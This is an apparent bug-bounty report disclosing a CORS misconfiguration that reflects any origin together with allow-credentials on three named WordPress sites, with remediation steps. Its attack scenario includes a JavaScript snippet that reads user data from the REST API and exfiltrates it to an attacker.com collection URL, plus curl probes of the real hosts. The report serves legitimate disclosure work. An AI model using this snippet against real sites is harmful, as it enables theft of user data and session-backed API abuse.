# CORS Full Wildcard Bypass with Credentials on WordPress Instances

**Report ID:** 97  
**Title:** CORS Full Wildcard Bypass (`Access-Control-Allow-Credentials: true`) on Three WordPress Sites  
**Severity:** High  
**CVSS 3.1:** 8.1 (AV:N/AC:L/PR:N/UI:R/S:U/C:H/I:H/A:N)  
**CWE:** CWE-942 (Permissive Cross-domain Policy with Untrusted Domains)  
**Affected Hosts:**
- `https://www.corporatetools.com/wp-json/`
- `https://www.northwestregisteredagent.com/wp-json/`
- `https://www.formed.com/wp-json/`

---

## Summary

All three WordPress installations in the NWRA/Corporate Tools ecosystem reflect **any arbitrary `Origin`** header in `Access-Control-Allow-Origin` while simultaneously returning `Access-Control-Allow-Credentials: true`. This configuration violates the CORS specification and allows any attacker-controlled website to make credentialed cross-origin requests (with cookies and authorization headers forwarded by the browser) to the full WordPress REST API surface on these three domains.

This is distinct from — and more severe than — the previously reported suffix-based CORS bypass (report #39), which requires an origin ending in `.corporatetools.com` or `.onlineaccount.net`. This vulnerability has **no such constraint**: any origin, including `https://attacker.com`, is accepted.

---

## Proof of Concept

### Request

```http
GET /wp-json/ HTTP/1.1
Host: www.northwestregisteredagent.com
Origin: https://attacker.com
X-HackerOne-Handle: peytonnafziger
```

### Response

```http
HTTP/2 200 OK
Access-Control-Allow-Origin: https://attacker.com
Access-Control-Allow-Credentials: true
Access-Control-Allow-Headers: Authorization, X-WP-Nonce, Content-Disposition, Content-MD5, Content-Type
Access-Control-Allow-Methods: OPTIONS, GET, POST, PUT, PATCH, DELETE
Access-Control-Expose-Headers: X-WP-Total, X-WP-TotalPages, Link
```

### Verified on all three hosts

```
# corporatetools.com WP
$ curl -si -H "Origin: https://attacker.com" https://www.corporatetools.com/wp-json/ | grep -i access-control-allow-origin
access-control-allow-origin: https://attacker.com

# northwestregisteredagent.com WP
$ curl -si -H "Origin: https://attacker.com" https://www.northwestregisteredagent.com/wp-json/ | grep -i access-control-allow-origin
access-control-allow-origin: https://attacker.com

# formed.com WP
$ curl -si -H "Origin: https://attacker.com" https://www.formed.com/wp-json/ | grep -i access-control-allow-origin
Access-Control-Allow-Origin: https://attacker.com
```

All three return `Access-Control-Allow-Credentials: true`.

The bypass applies to actual data endpoints, confirmed on NWRA:
```
$ curl -si -H "Origin: https://attacker.com" https://www.northwestregisteredagent.com/wp-json/wp/v2/posts?per_page=1
HTTP/2 200
access-control-allow-origin: https://attacker.com
access-control-allow-credentials: true
```

---

## Attack Scenario

1. Attacker hosts a page at `https://attacker.com/steal.html`
2. A logged-in WordPress admin or editor visits the attacker's page
3. The page executes JavaScript that makes a credentialed cross-origin request:

```javascript
fetch('https://www.northwestregisteredagent.com/wp-json/wp/v2/users?context=edit', {
  credentials: 'include'
})
.then(r => r.json())
.then(data => {
  // Exfiltrate user list including admin emails, roles, capabilities
  fetch('https://attacker.com/collect?d=' + btoa(JSON.stringify(data)));
});
```

4. Because the CORS policy reflects `attacker.com` with `ACAC: true`, the browser forwards the victim's WordPress session cookies
5. The attacker receives the authenticated response (user list, nonce values, private content, etc.)

### Nonce Theft → Full API Write Access

WordPress REST API write operations require an `X-WP-Nonce` header. Nonces are exposed in the authenticated `/wp-json/` index (`authentication.application-passwords.nonce`). Once stolen via this CORS bypass, an attacker can:

- Create/delete posts and pages
- Read private posts
- Enumerate all users (email addresses, roles)
- Modify user metadata
- Access any plugin-registered authenticated endpoint (rankings data, jobs API, link checker, etc.)

---

## Root Cause

WordPress's default CORS implementation in `WP_REST_Server::send_cors_headers()` reflects the `Origin` request header value directly into `Access-Control-Allow-Origin` without any allowlist validation. The WordPress core does not set `Access-Control-Allow-Credentials: true` by default; this indicates a site-level `add_filter('rest_send_cors_headers', ...)` or plugin customization is additionally setting the credentials header.

The combination — arbitrary origin reflection + allow-credentials — is explicitly prohibited by the CORS specification (RFC 9110 §11.5) and all major browsers, which block such responses.

---

## Impact

| Domain | Authenticated Endpoints at Risk |
|--------|-------------------------------|
| corporatetools.com | WP admin data, 356+ plugin-registered routes including RankMath analytics, MCP OAuth server, jobs API |
| northwestregisteredagent.com | WP admin data, 272+ plugin-registered routes |
| formed.com | WP admin data, frontend-toolbox-plugin routes |

Any logged-in WordPress user (not just admins) is affected. A logged-in subscriber or customer whose session cookie is forwarded would expose at minimum their own user data and any endpoints accessible to their role.

---

## Remediation

1. **Restrict `Access-Control-Allow-Origin`** to an explicit allowlist of trusted origins (e.g., `https://www.corporatetools.com`). Never reflect the request `Origin` value without allowlist validation.
2. **If `Access-Control-Allow-Credentials: true` is required**, it must only be paired with a specific, trusted, non-wildcard origin.
3. Apply the fix to all three WordPress instances: CT, NWRA, formed.com.
4. Audit any WordPress filters or plugins setting `Access-Control-Allow-Credentials: true` and restrict them.

---

## Timeline

- **2026-12-10**: Discovered during REST API surface mapping. Verified on all three WP hosts.
